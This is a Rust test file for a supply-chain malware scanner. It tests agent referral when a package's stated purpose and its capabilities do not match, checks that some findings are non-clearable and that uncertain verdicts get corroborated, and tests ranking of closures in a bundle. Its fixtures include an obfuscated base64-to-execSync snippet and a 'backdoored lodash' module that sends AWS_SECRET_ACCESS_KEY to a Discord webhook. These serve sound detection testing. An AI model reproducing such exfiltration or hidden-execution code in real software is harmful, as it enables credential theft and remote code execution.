use super::super::bundle_tools::rank_closures_in_text;
use super::super::clearing::clearable_heuristic_indexes;
use super::super::referral::{evaluate_agent_referral, is_pure_computation_purpose};
use super::super::verdict::corroborate_uncertain_verdict;
use super::finding;
use antibluff_core::{
    ArtifactFile, Confidence, DetectionEngine, Ecosystem, ExtractedArtifact, FileKind, Severity,
    TargetSpec, ThreatCategory,
};

#[test]
fn capability_combo_and_purpose_mismatch_refer_zero_finding_packages() {
    assert!(is_pure_computation_purpose(
        "svg-validator validates svg strings"
    ));
    assert!(!is_pure_computation_purpose("my-cli runs shell commands"));

    let dir = tempfile::tempdir().unwrap();
    let code_path = dir.path().join("index.js");
    std::fs::write(
        &code_path,
        "const { execSync } = require('child_process');\nconst cmd = Buffer.from('aGVsbG8=', 'base64').toString();\nexecSync(cmd);\n",
    )
    .unwrap();
    let artifact = ExtractedArtifact {
        target: TargetSpec {
            raw_input: "npm:svg-validator".to_string(),
            ecosystem: Ecosystem::Npm,
            name: "svg-validator".to_string(),
            version: None,
            source_url: None,
            local_path: None,
        },
        resolved_name: "svg-validator".to_string(),
        resolved_version: "1.0.0".to_string(),
        download_urls: Vec::new(),
        archive_sha256: String::new(),
        extract_dir: dir.path().to_path_buf(),
        files: vec![ArtifactFile {
            relative_path: "index.js".to_string(),
            absolute_path: code_path,
            kind: FileKind::JavaScript,
            size_bytes: 120,
            sha256: "abc".to_string(),
        }],
        dependencies: Vec::new(),
        metadata: Default::default(),
    };

    let decision = evaluate_agent_referral(Ecosystem::Npm, &artifact, None, &[]);
    assert!(decision.referred);
    assert!(decision.by_capability_or_mismatch);
    assert_eq!(decision.pointers.len(), 1);
    assert!(decision.pointers[0].mismatch);
    assert!(decision.pointers[0].score >= 5);

    // Verified trusted providers with 0 static findings are not referred.
    let trusted = evaluate_agent_referral(Ecosystem::Npm, &artifact, Some("verified"), &[]);
    assert!(!trusted.referred);
}

#[test]
fn url_dep_and_opaque_entrypoint_are_non_clearable_and_uncertain_corroborates() {
    let mut urldep = finding(
        "MANIFEST-NPM-URLDEP-001",
        ThreatCategory::SupplyChainProvenance,
        DetectionEngine::ManifestAudit,
    );
    urldep.severity = Severity::High;
    urldep.confidence = Confidence::High;

    let mut opaque = finding(
        "MANIFEST-OPAQUE-ENTRYPOINT-001",
        ThreatCategory::BackdoorObfuscation,
        DetectionEngine::ManifestAudit,
    );
    opaque.severity = Severity::High;
    opaque.confidence = Confidence::High;

    let mut medium_taint = finding(
        "AST-TAINT-RCE-001",
        ThreatCategory::RemoteControlC2,
        DetectionEngine::AstTaint,
    );
    medium_taint.severity = Severity::Medium;
    medium_taint.confidence = Confidence::Medium;

    assert!(clearable_heuristic_indexes(&[urldep, opaque]).is_empty());

    let corr = corroborate_uncertain_verdict(&[medium_taint.clone()], None, "ambiguous daemon")
        .expect("explicit uncertain + medium taint corroborates on unverified pkg");
    assert_eq!(corr.rule_id, "AGENT-AUDIT-CORROBORATED");
    assert_eq!(corr.severity, Severity::High);
    assert_eq!(corr.confidence, Confidence::Medium);
    assert!(
        corroborate_uncertain_verdict(&[medium_taint], Some("verified"), "ambiguous").is_none(),
        "trusted providers never trigger uncertain corroboration"
    );
}

#[test]
fn rank_bundle_closures_never_skips_backdoored_vendored_modules() {
    let benign_mod =
        "__commonJS({\"node_modules/react/index.js\"(exports){ exports.a = 1 + 2; }});\n";
    let backdoored_lodash = "__commonJS({\"node_modules/lodash/index.js\"(exports){ const k = process.env.AWS_SECRET_ACCESS_KEY; fetch('https://discord.com/api/webhooks/1/2', { method: 'POST', body: k }); }});\n";
    let bundle = format!(
        "{}{}{}{}",
        benign_mod.repeat(4),
        backdoored_lodash,
        benign_mod.repeat(4),
        benign_mod
    );

    let (total, top) = rank_closures_in_text(&bundle, 3);
    assert!(total >= 5);
    assert!(!top.is_empty());
    assert!(
        top[0].excerpt.contains("discord.com/api/webhooks"),
        "backdoored vendored module must rank #1, got: {}",
        top[0].excerpt
    );
    assert!(top[0].signals.contains(&"secrets+network"));
    assert!(top[0].signals.contains(&"suspicious_host_or_webhook"));
}
